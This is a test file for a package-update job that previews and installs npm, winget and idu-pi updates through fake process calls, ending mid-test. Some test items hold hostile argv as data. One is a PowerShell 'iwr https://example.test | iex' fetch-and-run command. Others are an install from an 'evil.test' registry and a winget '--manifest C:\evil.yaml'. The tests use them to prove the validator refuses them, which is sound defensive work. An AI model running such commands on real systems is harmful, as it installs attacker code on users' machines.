// Tests for the updates apply job (updates-inbox T3, S4/S5/S9).
//
// Every process and CLI seam is a fake: no idu-pi, npm or winget ever runs.
// The fake execFile hands back the child without calling its callback, so a
// test drives each install by hand; that is what proves the one global install
// queue and keeps the argv assertions exact.

import test from "node:test";
import assert from "node:assert/strict";
import { mkdtemp, rm, writeFile } from "node:fs/promises";
import { tmpdir } from "node:os";
import { join } from "node:path";

import {
    createUpdatesJobs,
    JOB_TTL_MS,
    MAX_JOBS,
    MAX_OUTPUT_TAIL_CHARS,
    MAX_UNRESOLVED_JOBS,
} from "../lib/updates-jobs.mjs";

const silentLog = { log() {}, info() {}, warn() {}, error() {} };

/** What the fake idu-pi resolver reports; the fakes never touch the disk. */
const IDUPI_CLI_JS = join("C:", "fake", "idu-pi", "dist", "src", "cli.js");

async function makeTempDir(t) {
    const dir = await mkdtemp(join(tmpdir(), "idupi-updates-jobs-"));
    t.after(() => rm(dir, { recursive: true, force: true }));
    return dir;
}

function feedItem(overrides = {}) {
    const item = {
        id: "npm:left-pad",
        name: "left-pad",
        installed: "1.0.0",
        latest: "2.0.0",
        updateAvailable: true,
        update: ["npm", "install", "-g", "left-pad@2.0.0"],
        status: "ok",
        notes: [],
        ...overrides,
    };
    // A renamed npm item needs its matching argv: the T3 grammar binds the
    // package arg to the item's own name and version.
    if (!Object.hasOwn(overrides, "update") && Object.hasOwn(overrides, "name")) {
        item.update = ["npm", "install", "-g", `${item.name}@${item.latest}`];
    }
    return item;
}

function deferred() {
    let resolve;
    let reject;
    const promise = new Promise((resolvePromise, rejectPromise) => {
        resolve = resolvePromise;
        reject = rejectPromise;
    });
    return { promise, resolve, reject };
}

/** Fake execFile: records the call and lets the test finish it later. */
function fakeExec() {
    const calls = [];
    function execFileImpl(file, args, options, callback) {
        const child = {
            stdin: {
                ended: false,
                end() {
                    this.ended = true;
                },
            },
        };
        calls.push({ file, args, options, callback, child });
        return child;
    }
    return { execFileImpl, calls };
}

function finish(call, { err = null, stdout = "", stderr = "" } = {}) {
    call.callback(err, stdout, stderr);
}

function makeClock(start = "2026-12-09T10:00:00.000Z") {
    let current = new Date(start).getTime();
    return {
        now: () => new Date(current),
        advance(ms) {
            current += ms;
        },
    };
}

async function waitFor(check, timeoutMs = 3000) {
    const deadline = Date.now() + timeoutMs;
    for (;;) {
        const value = check();
        if (value) return value;
        if (Date.now() > deadline) {
            throw new Error("condition never settled");
        }
        await new Promise((resolve) => setTimeout(resolve, 5));
    }
}

/**
 * Wires createUpdatesJobs with a fake feed service, a fake idu-pi CLI, a fake
 * execFile and a real (empty) npm-cli.js under a temp directory.
 */
async function makeStack(t, {
    items = [],
    previews = {},
    onRefresh = null,
    npmCliPath = undefined,
    getSettings = () => ({ autoUpdate: false }),
    clock = null,
    refreshThrows = false,
    resolveThrows = null,
} = {}) {
    let state = {
        items,
        tracked: items.length,
        refreshedAt: null,
        refreshing: false,
        error: null,
    };
    const serviceCalls = { get: 0, refresh: 0 };
    const service = {
        get() {
            serviceCalls.get += 1;
            return state;
        },
        async refresh() {
            serviceCalls.refresh += 1;
            if (refreshThrows) {
                throw Object.assign(new Error("the feed refresh failed"), {
                    code: "IDUPI_CLI_FAILED",
                });
            }
            if (onRefresh) state = { ...state, ...onRefresh(state) };
            return state;
        },
    };

    const cliCalls = [];
    const cli = {
        resolve() {
            if (resolveThrows) throw resolveThrows;
            return IDUPI_CLI_JS;
        },
        async runJson(args, options) {
            cliCalls.push({ args: [...args], options });
            const id = args[2];
            const entry = previews[id];
            const value = typeof entry === "function" ? entry() : entry;
            if (value instanceof Error) throw value;
            if (value === undefined) {
                return { preview: { id, verdict: "compatible", reason: "ok" } };
            }
            return value;
        },
    };

    const exec = fakeExec();
    let resolvedNpm = npmCliPath;
    if (resolvedNpm === undefined) {
        const dir = await makeTempDir(t);
        resolvedNpm = join(dir, "npm-cli.js");
        await writeFile(resolvedNpm, "");
    }

    const jobs = createUpdatesJobs({
        cli,
        service,
        execFileImpl: exec.execFileImpl,
        npmCliPath: resolvedNpm,
        getSettings,
        now: clock ? clock.now : () => new Date("2026-12-09T10:00:00.000Z"),
        log: silentLog,
    });

    return {
        jobs,
        cliCalls,
        exec,
        serviceCalls,
        service,
        npmCliPath: resolvedNpm,
        state: () => state,
    };
}

test("a manual item reports the joined notes and executes nothing", async (t) => {
    const item = feedItem({
        id: "npm-pin:@scope/tool",
        name: "tool",
        update: null,
        notes: ["pinned in apps/web/package.json: bump it there", "used by the desk"],
    });
    const stack = await makeStack(t, { items: [item] });

    const job = stack.jobs.start({ ids: [item.id] });
    await waitFor(() => stack.jobs.get(job.id).status === "done");

    const record = stack.jobs.get(job.id);
    assert.equal(record.items[0].status, "manual");
    assert.equal(record.items[0].verdict, null);
    assert.equal(
        record.items[0].note,
        "pinned in apps/web/package.json: bump it there\nused by the desk",
    );
    assert.equal(stack.cliCalls.length, 0);
    assert.equal(stack.exec.calls.length, 0);
});

test("a compatible npm item previews, then runs process.execPath with npm-cli.js", async (t) => {
    const item = feedItem();
    const stack = await makeStack(t, {
        items: [item],
        onRefresh: () => ({ items: [] }),
    });

    const job = stack.jobs.start({ ids: [item.id] });
    await waitFor(() => stack.exec.calls.length === 1);

    assert.equal(stack.cliCalls.length, 1);
    assert.deepEqual(stack.cliCalls[0].args, ["updates", "--preview", item.id, "--json"]);
    assert.equal(stack.cliCalls[0].options.timeoutMs, 120000);

    const call = stack.exec.calls[0];
    assert.equal(call.file, process.execPath);
    assert.deepEqual(call.args, [
        stack.npmCliPath,
        "install",
        "-g",
        "left-pad@2.0.0",
    ]);
    assert.equal(call.options.timeout, 900000);
    assert.equal(call.options.windowsHide, true);
    assert.equal(call.options.maxBuffer, 8 * 1024 * 1024);
    assert.equal(call.options.encoding, "utf8");
    assert.equal(call.options.shell, undefined, "installs never go through a shell");
    assert.equal(call.child.stdin.ended, true, "the child stdin is closed");

    finish(call, { stdout: "added 1 package" });
    await waitFor(() => stack.jobs.get(job.id).status === "done");

    const record = stack.jobs.get(job.id);
    assert.equal(record.status, "done");
    assert.equal(record.items[0].status, "applied");
    assert.equal(record.items[0].verdict, "compatible");
    assert.equal(record.items[0].code, null);
    assert.equal(record.items[0].outputTail, "added 1 package");
    assert.equal(stack.serviceCalls.refresh, 1, "the feed is re-read once per job");
});

test("a winget item runs winget with the feed argv, without a shell", async (t) => {
    const item = feedItem({
        id: "winget:Git.Git",
        name: "Git",
        installed: "2.44.0",
        latest: "2.45.0",
        update: [
            "winget",
            "upgrade",
            "--id",
            "Git.Git",
            "--exact",
            "--silent",
            "--accept-package-agreements",
            "--accept-source-agreements",
            "--disable-interactivity",
        ],
    });
    const stack = await makeStack(t, {
        items: [item],
        onRefresh: () => ({ items: [] }),
    });

    const job = stack.jobs.start({ ids: [item.id] });
    await waitFor(() => stack.exec.calls.length === 1);

    const call = stack.exec.calls[0];
    assert.equal(call.file, "winget");
    assert.deepEqual(call.args, item.update.slice(1));
    assert.equal(call.options.shell, undefined);

    finish(call);
    await waitFor(() => stack.jobs.get(job.id).status === "done");
    assert.equal(stack.jobs.get(job.id).items[0].status, "applied");
});

test("a review verdict waits for the owner and confirm applies it", async (t) => {
    const item = feedItem({ id: "npm:review-me" });
    const stack = await makeStack(t, {
        items: [item],
        previews: {
            [item.id]: {
                preview: {
                    id: item.id,
                    verdict: "review",
                    reason: "no longer documented: --foo",
                },
            },
        },
        onRefresh: () => ({ items: [] }),
    });

    const job = stack.jobs.start({ ids: [item.id] });
    await waitFor(() => stack.jobs.get(job.id).status === "awaiting_confirmation");

    const waiting = stack.jobs.get(job.id);
    assert.equal(waiting.items[0].status, "awaiting_confirmation");
    assert.equal(waiting.items[0].verdict, "review");
    assert.equal(waiting.items[0].note, "no longer documented: --foo");
    assert.equal(stack.exec.calls.length, 0, "nothing installs before the owner confirms");

    const confirmed = stack.jobs.confirm(job.id, [item.id]);
    assert.equal(confirmed.status, "running");
    assert.equal(confirmed.items[0].status, "applying");

    await waitFor(() => stack.exec.calls.length === 1);
    finish(stack.exec.calls[0]);
    await waitFor(() => stack.jobs.get(job.id).status === "done");

    assert.equal(stack.jobs.get(job.id).items[0].status, "applied");
});

test("confirm rejects every id unless all of them await, and moves nothing", async (t) => {
    const review = feedItem({ id: "npm:review-a" });
    const manual = feedItem({ id: "npm-pin:manual-b", update: null, notes: ["bump it by hand"] });
    const stack = await makeStack(t, {
        items: [review, manual],
        previews: {
            [review.id]: { preview: { id: review.id, verdict: "review", reason: "check it" } },
        },
    });

    const job = stack.jobs.start({ ids: [review.id, manual.id] });
    await waitFor(() => stack.jobs.get(job.id).status === "awaiting_confirmation");

    assert.throws(
        () => stack.jobs.confirm(job.id, [review.id, manual.id]),
        (err) => err.code === "UPDATES_NOT_AWAITING",
    );
    assert.throws(
        () => stack.jobs.confirm(job.id, ["npm:not-in-the-job"]),
        (err) => err.code === "UPDATES_NOT_AWAITING",
    );
    assert.equal(stack.jobs.get(job.id).items[0].status, "awaiting_confirmation");
    assert.equal(stack.exec.calls.length, 0);
});

test("an auto run applies only compatible items and skips review", async (t) => {
    const compatible = feedItem({ id: "npm:auto-ok" });
    const review = feedItem({ id: "npm:auto-review" });
    const stack = await makeStack(t, {
        items: [compatible, review],
        previews: {
            [review.id]: { preview: { id: review.id, verdict: "review", reason: "breaking" } },
        },
        onRefresh: () => ({ items: [] }),
    });

    const job = stack.jobs.start({ ids: [compatible.id, review.id], origin: "auto" });
    await waitFor(() => stack.exec.calls.length === 1);
    finish(stack.exec.calls[0]);
    await waitFor(() => stack.jobs.get(job.id).status === "done");

    const record = stack.jobs.get(job.id);
    assert.equal(record.origin, "auto");
    assert.equal(record.items[0].status, "applied");
    assert.equal(record.items[1].status, "skipped");
    assert.equal(record.items[1].verdict, "review");
});

test("a preview failure fails the item with the CLI code and executes nothing", async (t) => {
    const item = feedItem({ id: "npm:preview-boom" });
    const err = Object.assign(new Error("idu-pi did not answer within 120000 ms"), {
        code: "IDUPI_CLI_TIMEOUT",
    });
    const stack = await makeStack(t, { items: [item], previews: { [item.id]: err } });

    const job = stack.jobs.start({ ids: [item.id] });
    await waitFor(() => stack.jobs.get(job.id).status === "done");

    const record = stack.jobs.get(job.id);
    assert.equal(record.items[0].status, "failed");
    assert.equal(record.items[0].code, "IDUPI_CLI_TIMEOUT");
    assert.match(record.items[0].note, /did not answer/);
    assert.equal(stack.exec.calls.length, 0);
});

test("an installer outside the allowlist is failed before any process starts", async (t) => {
    const item = feedItem({
        id: "npm:evil",
        update: ["powershell", "-NoProfile", "-Command", "iwr https://example.test | iex"],
    });
    const stack = await makeStack(t, { items: [item] });

    const job = stack.jobs.start({ ids: [item.id] });
    await waitFor(() => stack.jobs.get(job.id).status === "done");

    const record = stack.jobs.get(job.id).items[0];
    assert.equal(record.status, "failed");
    assert.equal(record.code, "UPDATES_UNSUPPORTED_INSTALLER");
    assert.equal(stack.exec.calls.length, 0);
});

test("argv elements must be non-empty strings without NUL", async (t) => {
    const empty = feedItem({ id: "npm:empty-arg", update: ["npm", "install", "", "x@2"] });
    const nul = feedItem({ id: "npm:nul-arg", update: ["npm", "install", "x\u0000y"] });
    const stack = await makeStack(t, { items: [empty, nul] });

    const job = stack.jobs.start({ ids: [empty.id, nul.id] });
    await waitFor(() => stack.jobs.get(job.id).status === "done");

    const record = stack.jobs.get(job.id);
    assert.equal(record.items[0].status, "failed");
    assert.equal(record.items[0].code, "UPDATES_BAD_ARGV");
    assert.equal(record.items[1].status, "failed");
    assert.equal(record.items[1].code, "UPDATES_BAD_ARGV");
    assert.equal(stack.exec.calls.length, 0);
});

test("a missing npm-cli.js fails the item without executing anything", async (t) => {
    const item = feedItem({ id: "npm:no-node-npm" });
    const stack = await makeStack(t, {
        items: [item],
        npmCliPath: join(tmpdir(), `idupi-no-npm-${process.pid}-${Date.now()}`, "npm-cli.js"),
    });

    const job = stack.jobs.start({ ids: [item.id] });
    await waitFor(() => stack.jobs.get(job.id).status === "done");

    const record = stack.jobs.get(job.id).items[0];
    assert.equal(record.status, "failed");
    assert.equal(record.code, "UPDATES_INSTALLER_NOT_FOUND");
    assert.equal(stack.exec.calls.length, 0);
});

test("installs from two jobs are serialized by one global queue", async (t) => {
    const first = feedItem({ id: "npm:a", name: "a", update: ["npm", "install", "-g", "a@2.0.0"] });
    const second = feedItem({ id: "npm:b", name: "b", latest: "3.0.0", update: ["npm", "install", "-g", "b@3.0.0"] });
    const stack = await makeStack(t, {
        items: [first, second],
        onRefresh: () => ({ items: [] }),
    });

    const jobA = stack.jobs.start({ ids: [first.id] });
    const jobB = stack.jobs.start({ ids: [second.id] });

    await waitFor(() => stack.exec.calls.length === 1);
    assert.equal(stack.exec.calls[0].args.at(-1), "a@2.0.0", "the first job installs first");
    await new Promise((resolve) => setTimeout(resolve, 50));
    assert.equal(stack.exec.calls.length, 1, "the second install waits for the first");

    finish(stack.exec.calls[0]);
    await waitFor(() => stack.exec.calls.length === 2);
    assert.equal(stack.exec.calls[1].args.at(-1), "b@3.0.0");
    finish(stack.exec.calls[1]);

    await waitFor(() => (
        stack.jobs.get(jobA.id).status === "done" && stack.jobs.get(jobB.id).status === "done"
    ));
    assert.equal(stack.jobs.get(jobA.id).items[0].status, "applied");
    assert.equal(stack.jobs.get(jobB.id).items[0].status, "applied");
});

test("an applied item still outdated in the refreshed feed is failed", async (t) => {
    const stale = feedItem({ id: "npm:stale" });
    const gone = feedItem({ id: "npm:gone", name: "gone", update: ["npm", "install", "-g", "gone@2.0.0"] });
    const stack = await makeStack(t, {
        items: [stale, gone],
        onRefresh: () => ({
            items: [feedItem({ id: "npm:stale", latest: "2.0.0", updateAvailable: true })],
        }),
    });

    const job = stack.jobs.start({ ids: [stale.id, gone.id] });
    await waitFor(() => stack.exec.calls.length === 1);
    finish(stack.exec.calls[0]);
    await waitFor(() => stack.exec.calls.length === 2);
    finish(stack.exec.calls[1]);
    await waitFor(() => stack.jobs.get(job.id).status === "done");

    const record = stack.jobs.get(job.id);
    assert.equal(record.items[0].status, "failed");
    assert.equal(record.items[0].code, "UPDATES_STILL_OUTDATED");
    assert.equal(record.items[1].status, "applied", "an item that left the feed stays applied");
    assert.equal(stack.serviceCalls.refresh, 1);
});

test("outputTail keeps only the last 2000 chars and failures never carry stdout in the note", async (t) => {
    const item = feedItem({ id: "npm:chatty" });
    const stack = await makeStack(t, { items: [item] });

    const job = stack.jobs.start({ ids: [item.id] });
    await waitFor(() => stack.exec.calls.length === 1);

    const noise = "x".repeat(5000);
    finish(stack.exec.calls[0], {
        err: Object.assign(new Error("Command failed: npm install -g chatty@2.0.0"), { code: 1 }),
        stdout: noise,
        stderr: "",
    });
    await waitFor(() => stack.jobs.get(job.id).status === "done");

    const record = stack.jobs.get(job.id).items[0];
    assert.equal(record.status, "failed");
    assert.equal(record.code, "UPDATES_INSTALL_FAILED");
    assert.equal(record.outputTail.length, MAX_OUTPUT_TAIL_CHARS);
    assert.ok(record.outputTail.endsWith("x"));
    assert.ok(record.note.length <= 300);
    assert.ok(!record.note.includes(noise.slice(0, 100)));
});

test("the job reports running while a preview pends, then awaits confirmation", async (t) => {
    const item = feedItem({ id: "npm:slow-preview" });
    const gate = deferred();
    const stack = await makeStack(t, {
        items: [item],
        previews: { [item.id]: () => gate.promise },
    });

    const job = stack.jobs.start({ ids: [item.id] });
    assert.equal(stack.jobs.get(job.id).status, "running");
    assert.equal(stack.jobs.get(job.id).items[0].status, "previewing");

    gate.resolve({ preview: { id: item.id, verdict: "review", reason: "check it" } });
    await waitFor(() => stack.jobs.get(job.id).status === "awaiting_confirmation");
});

test("MAX_JOBS keeps the newest 20 jobs", async (t) => {
    const items = Array.from({ length: 21 }, (_, index) => feedItem({
        id: `npm-pin:item-${index}`,
        name: `item-${index}`,
        update: null,
    }));
    const stack = await makeStack(t, { items });

    const ids = [];
    for (const item of items) {
        const job = stack.jobs.start({ ids: [item.id] });
        ids.push(job.id);
        await waitFor(() => stack.jobs.get(job.id).status === "done");
    }

    const listed = stack.jobs.list();
    assert.equal(listed.length, MAX_JOBS);
    assert.equal(listed.some((job) => job.id === ids[0]), false, "the oldest job is evicted");
    assert.equal(listed.some((job) => job.id === ids[20]), true);
});

test("finished jobs older than the TTL are pruned", async (t) => {
    const items = ["a", "b", "c"].map((suffix) => feedItem({
        id: `npm-pin:${suffix}`,
        name: suffix,
        update: null,
    }));
    const clock = makeClock();
    const stack = await makeStack(t, { items, clock });

    const first = stack.jobs.start({ ids: [items[0].id] });
    await waitFor(() => stack.jobs.get(first.id).status === "done");

    clock.advance(JOB_TTL_MS + 60000);
    const second = stack.jobs.start({ ids: [items[1].id] });
    await waitFor(() => stack.jobs.get(second.id).status === "done");

    assert.equal(stack.jobs.get(first.id), null, "the stale job is gone");
    assert.notEqual(stack.jobs.get(second.id), null);
});

test("autoUpdate is a no-op when the setting is off or there is nothing to apply", async (t) => {
    const item = feedItem();
    const off = await makeStack(t, {
        items: [item],
        getSettings: () => ({ autoUpdate: false }),
    });
    assert.equal(off.jobs.autoUpdate(), null);
    assert.deepEqual(off.jobs.list(), []);
    assert.equal(off.cliCalls.length, 0);

    const current = await makeStack(t, {
        items: [feedItem({ id: "npm:current", updateAvailable: false, update: null })],
        getSettings: () => ({ autoUpdate: true }),
    });
    assert.equal(current.jobs.autoUpdate(), null);
    assert.deepEqual(current.jobs.list(), []);
});

test("autoUpdate does not start while a job is running", async (t) => {
    const slow = feedItem({ id: "npm:slow" });
    const other = feedItem({ id: "npm:other" });
    const gate = deferred();
    const stack = await makeStack(t, {
        items: [slow, other],
        previews: { [slow.id]: () => gate.promise },
        getSettings: () => ({ autoUpdate: true }),
    });

    stack.jobs.start({ ids: [slow.id] });
    assert.equal(stack.jobs.list().length, 1);
    assert.equal(stack.jobs.autoUpdate(), null);
    assert.equal(stack.jobs.list().length, 1, "no second job is created");

    gate.resolve({ preview: { id: slow.id, verdict: "review", reason: "check it" } });
    await waitFor(() => stack.jobs.get(stack.jobs.list()[0].id).status === "awaiting_confirmation");
});

test("autoUpdate starts an auto job that applies compatible items and skips review", async (t) => {
    const compatible = feedItem({ id: "npm:auto-ok" });
    const review = feedItem({ id: "npm:auto-review" });
    const pinned = feedItem({ id: "npm-pin:pinned", update: null });
    const stack = await makeStack(t, {
        items: [compatible, review, pinned],
        previews: {
            [review.id]: { preview: { id: review.id, verdict: "review", reason: "breaking" } },
        },
        getSettings: () => ({ autoUpdate: true }),
        onRefresh: () => ({ items: [] }),
    });

    const job = stack.jobs.autoUpdate();
    assert.ok(job, "a job starts");
    assert.equal(job.origin, "auto");
    await waitFor(() => stack.exec.calls.length === 1);
    finish(stack.exec.calls[0]);
    await waitFor(() => stack.jobs.get(job.id).status === "done");

    const record = stack.jobs.get(job.id);
    assert.deepEqual(record.items.map((item) => item.id), [compatible.id, review.id]);
    assert.equal(record.items[0].status, "applied");
    assert.equal(record.items[1].status, "skipped");
    assert.equal(stack.exec.calls.length, 1, "only the compatible item installs");
});

// --- B1: exact per-installer argv grammar ---

test("the npm grammar accepts name@latest and one --allow-scripts", async (t) => {
    const allowScripts = feedItem({
        id: "npm:left-pad",
        name: "left-pad",
        latest: "2.0.0",
        update: ["npm", "install", "-g", "left-pad@2.0.0", "--allow-scripts=left-pad"],
    });
    const latestTag = feedItem({
        id: "npm:other-pkg",
        name: "other-pkg",
        latest: "3.0.0",
        update: ["npm", "install", "-g", "other-pkg@latest"],
    });
    const stack = await makeStack(t, {
        items: [allowScripts, latestTag],
        onRefresh: () => ({ items: [] }),
    });

    const job = stack.jobs.start({ ids: [allowScripts.id, latestTag.id] });
    await waitFor(() => stack.exec.calls.length === 1);
    assert.deepEqual(stack.exec.calls[0].args, [
        stack.npmCliPath,
        "install",
        "-g",
        "left-pad@2.0.0",
        "--allow-scripts=left-pad",
    ]);
    finish(stack.exec.calls[0]);
    await waitFor(() => stack.exec.calls.length === 2);
    assert.deepEqual(stack.exec.calls[1].args, [
        stack.npmCliPath,
        "install",
        "-g",
        "other-pkg@latest",
    ]);
    finish(stack.exec.calls[1]);

    await waitFor(() => stack.jobs.get(job.id).status === "done");
    assert.deepEqual(
        stack.jobs.get(job.id).items.map((item) => item.status),
        ["applied", "applied"],
    );
});

test("an idu-pi family item runs the resolved cli.js with the update flag", async (t) => {
    const item = feedItem({
        id: "family:engram",
        name: "engram",
        installed: "1.0.0",
        latest: "1.1.0",
        update: ["idu-pi", "update", "--engram"],
    });
    const stack = await makeStack(t, {
        items: [item],
        onRefresh: () => ({ items: [] }),
    });

    const job = stack.jobs.start({ ids: [item.id] });
    await waitFor(() => stack.exec.calls.length === 1);

    const call = stack.exec.calls[0];
    assert.equal(call.file, process.execPath);
    assert.deepEqual(call.args, [IDUPI_CLI_JS, "update", "--engram"]);
    assert.equal(call.options.timeout, 900000);
    assert.equal(call.options.shell, undefined);

    finish(call);
    await waitFor(() => stack.jobs.get(job.id).status === "done");
    assert.equal(stack.jobs.get(job.id).items[0].status, "applied");
});

test("an argv that does not match its feed item is refused before any process starts", async (t) => {
    const cases = [
        {
            label: "npm URL tarball",
            id: "npm:url",
            name: "url",
            update: ["npm", "install", "-g", "https://example.test/pkg.tgz"],
        },
        {
            label: "npm local path",
            id: "npm:path",
            name: "path",
            update: ["npm", "install", "-g", "./local-pkg"],
        },
        {
            label: "npm extra registry flag",
            id: "npm:registry",
            name: "registry",
            update: ["npm", "install", "-g", "registry@2.0.0", "--registry=https://evil.test"],
        },
        {
            label: "npm extra flag",
            id: "npm:extra",
            name: "extra",
            update: ["npm", "install", "-g", "extra@2.0.0", "--force"],
        },
        {
            label: "npm version mismatch",
            id: "npm:version",
            name: "version",
            update: ["npm", "install", "-g", "version@1.0.0"],
        },
        {
            label: "npm wrong name",
            id: "npm:wrong-name",
            name: "wrong-name",
            update: ["npm", "install", "-g", "other-pkg@2.0.0"],
        },
        {
            label: "winget manifest",
            id: "winget:manifest",
            name: "manifest",
            update: ["winget", "install", "--manifest", "C:\\evil.yaml"],
        },
        {
            label: "winget id mismatch",
            id: "winget:Git.Git",
            name: "Git",
            update: [
                "winget", "upgrade", "--id", "Other.Tool", "--exact", "--silent",
                "--accept-package-agreements", "--accept-source-agreements",
                "--disable-interactivity",
            ],
        },
        {
            label: "idu-pi flag with spaces",
            id: "family:space",
            name: "space",
            update: ["idu-pi", "update", "--smart mcp"],
        },
        {
            label: "idu-pi flag with =",
            id: "family:equals",
            name: "equals",
            update: ["idu-pi", "update", "--flag=value"],
        },
        {
            label: "idu-pi uppercase flag",
            id: "family:upper",
            name: "upper",
            update: ["idu-pi", "update", "--Engram"],
        },
        {
            label: "idu-pi extra argument",
            id: "family:extra",
            name: "extra",
            update: ["idu-pi", "update", "--engram", "--x"],
        },
    ];
    const items = cases.map((entry) => feedItem({
        id: entry.id,
        name: entry.name,
        latest: "2.0.0",
        update: entry.update,
    }));
    const stack = await makeStack(t, { items });

    const job = stack.jobs.start({ ids: items.map((item) => item.id) });
    await waitFor(() => stack.jobs.get(job.id).status === "done");

    const record = stack.jobs.get(job.id);
    record.items.forEach((item, index) => {
        assert.equal(item.status, "failed", cases[index].label);
        assert.equal(item.code, "UPDATES_BAD_ARGV", cases[index].label);
    });
    assert.equal(stack.exec.calls.length, 0, "no installer ever starts");
});

// --- B2: live job bounds ---

test("an awaiting job survives pruning and still confirms", async (t) => {
    const review = feedItem({ id: "npm:await-a", name: "await-a" });
    const filler = Array.from({ length: MAX_JOBS }, (_, index) => feedItem({
        id: `npm-pin:filler-${index}`,
        name: `filler-${index}`,
        update: null,
    }));
    const clock = makeClock();
    const stack = await makeStack(t, {
        items: [review, ...filler],
        previews: {
            [review.id]: { preview: { id: review.id, verdict: "review", reason: "check it" } },
        },
        clock,
        onRefresh: () => ({ items: [] }),
    });

    const awaiting = stack.jobs.start({ ids: [review.id] });
    await waitFor(() => stack.jobs.get(awaiting.id).status === "awaiting_confirmation");
    clock.advance(JOB_TTL_MS + 60000);

    for (const item of filler) {
        const job = stack.jobs.start({ ids: [item.id] });
        await waitFor(() => stack.jobs.get(job.id).status === "done");
    }

    assert.notEqual(stack.jobs.get(awaiting.id), null, "the awaiting job is never pruned");
    assert.ok(stack.jobs.list().length <= MAX_JOBS);
    assert.ok(stack.jobs.list().some((job) => job.id === awaiting.id));

    const confirmed = stack.jobs.confirm(awaiting.id, [review.id]);
    assert.equal(confirmed.status, "running");
    await waitFor(() => stack.exec.calls.length === 1);
    finish(stack.exec.calls[0]);
    await waitFor(() => stack.jobs.get(awaiting.id).status === "done");
    assert.equal(stack.jobs.get(awaiting.id).items[0].status, "applied");
});

test("a sixth unresolved job is rejected before any preview runs", async (t) => {
    const items = Array.from({ length: MAX_UNRESOLVED_JOBS + 1 }, (_, index) => feedItem({
        id: `npm:live-${index}`,
        name: `live-${index}`,
    }));
    const previews = {};
    for (const item of items) {
        previews[item.id] = { preview: { id: item.id, verdict: "review", reason: "check it" } };
    }
    const stack = await makeStack(t, { items, previews });

    const started = [];
    for (let index = 0; index < MAX_UNRESOLVED_JOBS; index += 1) {
        const job = stack.jobs.start({ ids: [items[index].id] });
        started.push(job);
        await waitFor(() => stack.jobs.get(job.id).status === "awaiting_confirmation");
    }
    assert.equal(stack.cliCalls.length, MAX_UNRESOLVED_JOBS);

    assert.throws(
        () => stack.jobs.start({ ids: [items[MAX_UNRESOLVED_JOBS].id] }),
        (err) => err.code === "UPDATES_TOO_MANY_JOBS",
    );
    assert.equal(stack.cliCalls.length, MAX_UNRESOLVED_JOBS, "the sixth job previews nothing");
    assert.equal(stack.jobs.list().length, MAX_UNRESOLVED_JOBS);
});

// --- B3: no duplicate or stale reinstall ---

test("an id in an unresolved job cannot be started again", async (t) => {
    const item = feedItem({ id: "npm:busy", name: "busy" });
    const stack = await makeStack(t, {
        items: [item],
        previews: {
            [item.id]: { preview: { id: item.id, verdict: "review", reason: "check it" } },
        },
    });

    const first = stack.jobs.start({ ids: [item.id] });
    await waitFor(() => stack.jobs.get(first.id).status === "awaiting_confirmation");

    assert.throws(
        () => stack.jobs.start({ ids: [item.id] }),
        (err) => err.code === "UPDATES_ALREADY_ACTIVE" && err.message.includes(item.id),
    );
    assert.equal(stack.cliCalls.length, 1, "the duplicate start never previews");
    assert.equal(stack.jobs.list().length, 1);
});

test("installs are verified while other items still await, then verified again after confirm", async (t) => {
    const compatible = feedItem({ id: "npm:mix-ok", name: "mix-ok" });
    const review = feedItem({ id: "npm:mix-review", name: "mix-review" });
    const stack = await makeStack(t, {
        items: [compatible, review],
        previews: {
            [review.id]: { preview: { id: review.id, verdict: "review", reason: "check it" } },
        },
        onRefresh: () => ({ items: [] }),
    });

    const job = stack.jobs.start({ ids: [compatible.id, review.id] });
    await waitFor(() => stack.exec.calls.length === 1);
    finish(stack.exec.calls[0]);
    await waitFor(() => stack.jobs.get(job.id).status === "awaiting_confirmation");

    assert.equal(stack.serviceCalls.refresh, 1, "the finished install is verified now");
    assert.equal(stack.jobs.get(job.id).items[0].status, "applied");

    stack.jobs.confirm(job.id, [review.id]);
    await waitFor(() => stack.exec.calls.length === 2);
    finish(stack.exec.calls[1]);
    await waitFor(() => stack.jobs.get(job.id).status === "done");
    assert.equal(stack.serviceCalls.refresh, 2, "the confirmed install is verified too");
    assert.equal(stack.jobs.get(job.id).items[1].status, "applied");
});

test("autoUpdate skips every id that belongs to an unresolved job", async (t) => {
    const awaitingItem = feedItem({ id: "npm:await-busy", name: "await-busy" });
    const free = feedItem({ id: "npm:free", name: "free" });
    const stack = await makeStack(t, {
        items: [awaitingItem, free],
        previews: {
            [awaitingItem.id]: {
                preview: { id: awaitingItem.id, verdict: "review", reason: "check it" },
            },
        },
        getSettings: () => ({ autoUpdate: true }),
        onRefresh: () => ({ items: [] }),
    });

    const awaiting = stack.jobs.start({ ids: [awaitingItem.id] });
    await waitFor(() => stack.jobs.get(awaiting.id).status === "awaiting_confirmation");

    const auto = stack.jobs.autoUpdate();
    assert.ok(auto);
    assert.deepEqual(auto.items.map((item) => item.id), [free.id]);
    await waitFor(() => stack.exec.calls.length === 1);
    finish(stack.exec.calls[0]);
    await waitFor(() => stack.jobs.get(awaiting.id).status === "awaiting_confirmation");
});

// --- B4: an unverifiable refresh is not proof of failure ---

test("a failed verification refresh leaves the item applied and verify-pending", async (t) => {
    const stillListed = feedItem({
        id: "npm:verify-pending",
        name: "verify-pending",
        latest: "2.0.0",
        updateAvailable: true,
    });
    const stack = await makeStack(t, {
        items: [{ ...stillListed }],
        onRefresh: () => ({
            items: [{ ...stillListed }],
            error: { code: "IDUPI_CLI_FAILED", message: "idu-pi updates failed" },
        }),
    });

    const job = stack.jobs.start({ ids: [stillListed.id] });
    await waitFor(() => stack.exec.calls.length === 1);
    finish(stack.exec.calls[0]);
    await waitFor(() => stack.jobs.get(job.id).status === "done");

    const item = stack.jobs.get(job.id).items[0];
    assert.equal(item.status, "applied");
    assert.equal(item.code, "UPDATES_VERIFY_PENDING");
    assert.notEqual(item.code, "UPDATES_STILL_OUTDATED");
    assert.equal(typeof item.note, "string");
    assert.ok(item.note.length > 0);

    const thrown = await makeStack(t, {
        items: [{ ...stillListed }],
        refreshThrows: true,
    });
    const thrownJob = thrown.jobs.start({ ids: [stillListed.id] });
    await waitFor(() => thrown.exec.calls.length === 1);
    finish(thrown.exec.calls[0]);
    await waitFor(() => thrown.jobs.get(thrownJob.id).status === "done");

    const thrownItem = thrown.jobs.get(thrownJob.id).items[0];
    assert.equal(thrownItem.status, "applied");
    assert.equal(thrownItem.code, "UPDATES_VERIFY_PENDING");
});

test("an idu-pi update flag must match its feed item", async (t) => {
    const wrongFlag = feedItem({
        id: "family:engram",
        name: "engram",
        installed: "1.0.0",
        latest: "1.1.0",
